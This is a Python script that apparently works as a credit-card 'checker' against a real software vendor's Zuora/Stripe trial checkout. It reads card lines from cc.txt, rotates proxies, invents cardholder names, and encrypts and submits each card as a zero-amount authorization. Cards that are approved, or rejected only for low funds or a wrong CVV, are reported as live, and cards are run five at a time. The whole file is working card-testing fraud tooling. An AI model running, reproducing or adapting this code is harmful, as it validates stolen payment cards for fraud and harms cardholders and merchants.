import asyncio
import re, random, string, time, base64
from urllib.parse import quote
from faker import Faker
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5
import httpx


def load_proxy(path: str = "proxies.txt") -> str:
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            lines = [l.strip() for l in f if l.strip() and not l.strip().startswith("#")]
        if lines:
            return random.choice(lines)
    except FileNotFoundError:
        pass
    return ""


def proxy_url(proxy_str: str) -> str:
    if not proxy_str:
        return None
    raw = proxy_str.strip()
    if raw.startswith("https://"):
        return "http://" + raw[8:]
    return raw if raw.startswith("http://") else f"http://{raw}"


def fake_data():
    fake = Faker("en_US")
    return {"name": fake.first_name(), "last": fake.last_name()}


def verify_card(text: str) -> dict:
    parts  = re.split(r'\s*[|/,]\s*|\s+', text.strip())
    number, month, year, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
    year   = f"20{year}" if len(year) == 2 else year
    if number.startswith("3"):   brand = "AmericanExpress"
    elif number.startswith("4"): brand = "Visa"
    elif number.startswith("5"): brand = "MasterCard"
    elif number.startswith("6"): brand = "Discover"
    else:                        brand = "Visa"
    return {'number': number, 'month': month, 'year': year, 'cvv': cvv, 'brand': brand}


def capture(text: str, start: str, end: str) -> str:
    try:
        return text.split(start)[1].split(end)[0]
    except Exception:
        return ""


def zuora_encode(cc: str, cvv: str, month: str, year: str) -> bytes:
    random_ip = ".".join(str(random.randint(0, 255)) for _ in range(4))
    return base64.b64encode(f"#{random_ip}#{cc}#{cvv}#{month}#{year}".encode())


def zuora_encrypt(encoded_data: bytes, public_key: str) -> str:
    key_str   = f"-----BEGIN PUBLIC KEY-----\n{public_key.strip()}\n-----END PUBLIC KEY-----"
    key       = RSA.import_key(key_str)
    cipher    = PKCS1_v1_5.new(key)
    encrypted = cipher.encrypt(encoded_data)
    return base64.b64encode(encrypted).decode()


async def process(text: str, retries: int = 0) -> dict:

    data  = fake_data()
    now_t = time.time()
    card  = verify_card(text)
    prx   = proxy_url(load_proxy())

    try:
        async with httpx.AsyncClient(follow_redirects=True, verify=False, timeout=30.0,
                                     headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"},
                                     proxy=prx) as s:

            await s.get("https://ssogateway.chaos.com/api/v1/session")
            await s.post("https://orders.chaos.com/api/v1/webshop/validate/address", json={"zipCode": "33054", "city": "New York", "country": "US", "address": "3860 NW 125th St"})

            r3  = await s.post("https://orders.chaos.com/api/v1/webshop/payments/page-signature",
                               headers={"Content-Type": "application/json"},
                               json={"pageId": "8a12989f87b6eec70187c1f9f7e214b8"})
            t3  = r3.text
            sig = capture(t3, '"signature":"', '"')
            if not sig:
                raise RuntimeError("Signature not found")
            sig = quote(sig)
            ti  = quote(capture(t3, '"tenantId":"', '"'))
            to  = quote(capture(t3, '"token":"', '"'))

            r4  = await s.get(f"https://www.zuora.com/apps/PublicHostedPageLite.do?method=requestPage&host=https://www.chaos.com/enscape/trial&fromHostedPage=true&signature={sig}&token={to}&tenantId={ti}&style=inline&id=8a12989f87b6eec70187c1f9f7e214b8&submitEnabled=true&locale=en&authorizationAmount=0&field_currency=USD&customizeErrorRequired=true&zlog_level=warn")
            t4  = r4.text
            tk  = capture(t4, '"token" value="', '"')
            sig = quote(capture(t4, '"signature" value="', '"'))
            key = capture(t4, '"field_key" value="', '"')

            enc_data = zuora_encode(card['number'], card['cvv'], card['month'], card['year'])
            zuora    = quote(zuora_encrypt(enc_data, key))

            r5 = await s.post("https://www.zuora.com/apps/PublicHostedPageLite.do",
                              headers={"Host": "www.zuora.com", "content-type": "application/x-www-form-urlencoded; charset=UTF-8", "X-Requested-With": "XMLHttpRequest"},
                              data=f"method=submitPage&id=8a12989f87b6eec70187c1f9f7e214b8&tenantId={ti}&token={tk}&signature={sig}&paymentGateway=&field_authorizationAmount=0&field_screeningAmount=&field_currency=USD&field_key=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAw%2FPj83U19IjYxkXylsnhQ7raV%2FTwK6cXuPtozVkzLcPnlgYD0aA5Y19UvKHea42qtrGfDSMB24AlbfGy0Skke1xpow5UXrlHZZXO6vPKLd6hwec9ironFmv%2BTThxZtiH06lfdU2LJbPSFTwxfmi%2Fs4L6VmFnCq9APRAYZf66OEetVN7bq6pOf9tmsy3b%2BJEsXezT7XnkVqCSztX1hrvSd4LFeQ1D%2Fx1YESun%2FopXUsMFi%2FATNe1OqZX9T05X3DGFtVCJpIWb2rpMY5aFdyFnoq0p1JScTdxBO4XPFNWaUXL1aCd5GTn2BrW846SgUcqLGiEEYXaCVA0%2BObERwvmwdwIDAQAB&field_style=inline&jsVersion=&field_submitEnabled=true&field_callbackFunctionEnabled=&field_signatureType=&host=https%3A%2F%2Fwww.chaos.com%2Fenscape%2Ftrial&encrypted_fields=%23field_ipAddress%23field_creditCardNumber%23field_cardSecurityCode%23field_creditCardExpirationMonth%23field_creditCardExpirationYear&encrypted_values={zuora}&customizeErrorRequired=true&fromHostedPage=true&isGScriptLoaded=false&is3DSEnabled=&checkDuplicated=&captchaRequired=&captchaSiteKey=&field_mitConsentAgreementSrc=&field_mitConsentAgreementRef=&field_mitCredentialProfileType=&field_agreementSupportedBrands=&paymentGatewayType=Stripe&paymentGatewayVersion=2&is3DS2Enabled=true&cardMandateEnabled=false&zThreeDs2TxId=&threeDs2token=&threeDs2Sig=&threeDs2Ts=&threeDs2OnStep=&threeDs2GwData=&doPayment=&storePaymentMethod=&documents=&xjd28s_6sk=627f82ccf6bf42c8b24bc62a5cb4391d&pmId=&button_outside_force_redirect=false&browserScreenHeight=1080&browserScreenWidth=1920&field_passthrough1=&field_passthrough2=&field_passthrough3=&field_passthrough4=&field_passthrough5=&field_passthrough6=&field_passthrough7=&field_passthrough8=&field_passthrough9=&field_passthrough10=&field_passthrough11=&field_passthrough12=&field_passthrough13=&field_passthrough14=&field_passthrough15=&stripePublishableKey=pk_live_51CQbcBBIMaTsg03r0AO1dYi0nEEJJHFum0RWdoJJDW4zppM1B02RhBa5YrEfjadj5rOGAeLFDoCcAjwogcxCYqXv00ok1W8cw7&isRSIEnabled=false&radarSessionId=&field_accountId=&field_gatewayName=&field_deviceSessionId=&field_ipAddress=&field_useDefaultRetryRule=&field_paymentRetryWindow=&field_maxConsecutivePaymentFailures=&field_creditCardType={card['brand']}&field_creditCardNumber=&field_creditCardExpirationMonth=&field_creditCardExpirationYear=&field_cardSecurityCode=&field_creditCardHolderName={data['name']}+{data['last']}&encodedZuoraIframeInfo=eyJpc0Zvcm1FeGlzdCI6dHJ1ZSwiaXNGb3JtSGlkZGVuIjpmYWxzZSwienVvcmFFbmRwb2ludCI6Imh0dHBzOi8vd3d3Lnp1b3JhLmNvbS9hcHBzLyIsImZvcm1XaWR0aCI6MzI5LCJmb3JtSGVpZ2h0IjozOTIsImxheW91dFN0eWxlIjoiYnV0dG9uSW5zaWRlIiwienVvcmFKc1ZlcnNpb24iOiIiLCJmb3JtRmllbGRzIjpbeyJpZCI6ImZvcm0tZWxlbWVudC1jcmVkaXRDYXJkVHlwZSIsImV4aXN0cyI6dHJ1ZSwiaXNIaWRkZW4iOmZhbHNlfSx7ImlkIjoiaW5wdXQtY3JlZGl0Q2FyZE51bWJlciIsImV4aXN0cyI6dHJ1ZSwiaXNIaWRkZW4iOmZhbHNlfSx7ImlkIjoiaW5wdXQtY3JlZGl0Q2FyZEV4cGlyYXRpb25ZZWFyIiwiZXhpc3RzIjp0cnVlLCJpc0hpZGRlbiI6ZmFsc2V9LHsiaWQiOiJpbnB1dC1jcmVkaXRDYXJkSG9sZGVyTmFtZSIsImV4aXN0cyI6dHJ1ZSwiaXNIaWRkZW4iOmZhbHNlfSx7ImlkIjoiaW5wdXQtY3JlZGl0Q2FyZENvdW50cnkiLCJleGlzdHMiOmZhbHNlLCJpc0hpZGRlbiI6dHJ1ZX0seyJpZCI6ImlucHV0LWNyZWRpdENhcmRTdGF0ZSIsImV4aXN0cyI6ZmFsc2UsImlzSGlkZGVuIjp0cnVlfSx7ImlkIjoiaW5wdXQtY3JlZGl0Q2FyZEFkZHJlc3MxIiwiZXhpc3RzIjpmYWxzZSwiaXNIaWRkZW4iOnRydWV9LHsiaWQiOiJpbnB1dC1jcmVkaXRDYXJkQWRkcmVzczIiLCJleGlzdHMiOmZhbHNlLCJpc0hpZGRlbiI6dHJ1ZX0seyJpZCI6ImlucHV0LWNyZWRpdENhcmRDaXR5IiwiZXhpc3RzIjpmYWxzZSwiaXNIaWRkZW4iOnRydWV9LHsiaWQiOiJpbnB1dC1jcmVkaXRDYXJkUG9zdGFsQ29kZSIsImV4aXN0cyI6ZmFsc2UsImlzSGlkZGVuIjp0cnVlfSx7ImlkIjoiaW5wdXQtcGhvbmUiLCJleGlzdHMiOmZhbHNlLCJpc0hpZGRlbiI6dHJ1ZX0seyJpZCI6ImlucHV0LWVtYWlsIiwiZXhpc3RzIjpmYWxzZSwiaXNIaWRkZW4iOnRydWV9XX0%3D")
            t5  = r5.text
            total_time = round(time.time() - now_t, 2)

            msg = capture(t5, '"errorMessage":"', '"')
            st  = capture(t5, '"success":"', '"')
            sta = capture(t5, '"status":"', '"')
            if not msg:
                msg = sta or "Unknown response"

            if st == "true" or sta == "authorized":
                return {"status": True, "success": True, "response": "Approved", "apiResponse": "Approved! ✅", "time": total_time, "retries": str(retries), "gateway": "Zuora Stripe"}
            if any(kw in msg.lower() for kw in ("funds", "security code is incorrect", "incorrect_zip")):
                return {"status": True, "success": True, "response": msg, "apiResponse": "Approved! ✅", "time": total_time, "retries": str(retries), "gateway": "Zuora Stripe"}
            if "too many submissions" in msg.lower():
                return {"status": True, "success": False, "response": "Rate Limit", "apiResponse": "Declined! ❌", "time": total_time, "retries": str(retries), "gateway": "Zuora Stripe"}
            return {"status": True, "success": False, "response": msg, "apiResponse": "Declined! ❌", "time": total_time, "retries": str(retries), "gateway": "Zuora Stripe"}

    except Exception as error:
        err_str = str(error)
        if retries < 3:
            return await process(text, retries=retries + 1)
        return {"status": False, "success": False, "response": err_str[:150], "retries": str(retries), "apiResponse": "Error", "gateway": "Zuora Stripe"}


def load_ccs(path: str = "cc.txt") -> list[str]:
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return [ln.strip() for ln in f if ln.strip() and not ln.strip().startswith("#")]
    except FileNotFoundError:
        return []


async def run_massive(cc_path: str = "cc.txt") -> None:
    lines = load_ccs(cc_path)
    if not lines:
        print(f"[!] {cc_path} empty or not found.")
        return
    print(f"[*] @NovaVeb | {len(lines)} cards | concurrent=5")
    sem = asyncio.Semaphore(5)

    async def do(line: str) -> None:
        async with sem:
            out  = await process(line)
            api  = out.get("apiResponse", "")
            resp = out.get("response", "")
            print(f" {line} | {api} | {resp}")

    await asyncio.gather(*[do(ln) for ln in lines])


if __name__ == "__main__":
    import sys
    if len(sys.argv) > 1 and sys.argv[1] == "single":
        card = sys.argv[2] if len(sys.argv) > 2 else "5264246815698542|11|2027|991"
        async def _single():
            out  = await process(card)
            api  = out.get("apiResponse", "")
            resp = out.get("response", "")
            print(f" {card} | {api} | {resp}")
        asyncio.run(_single())
    else:
        asyncio.run(run_massive())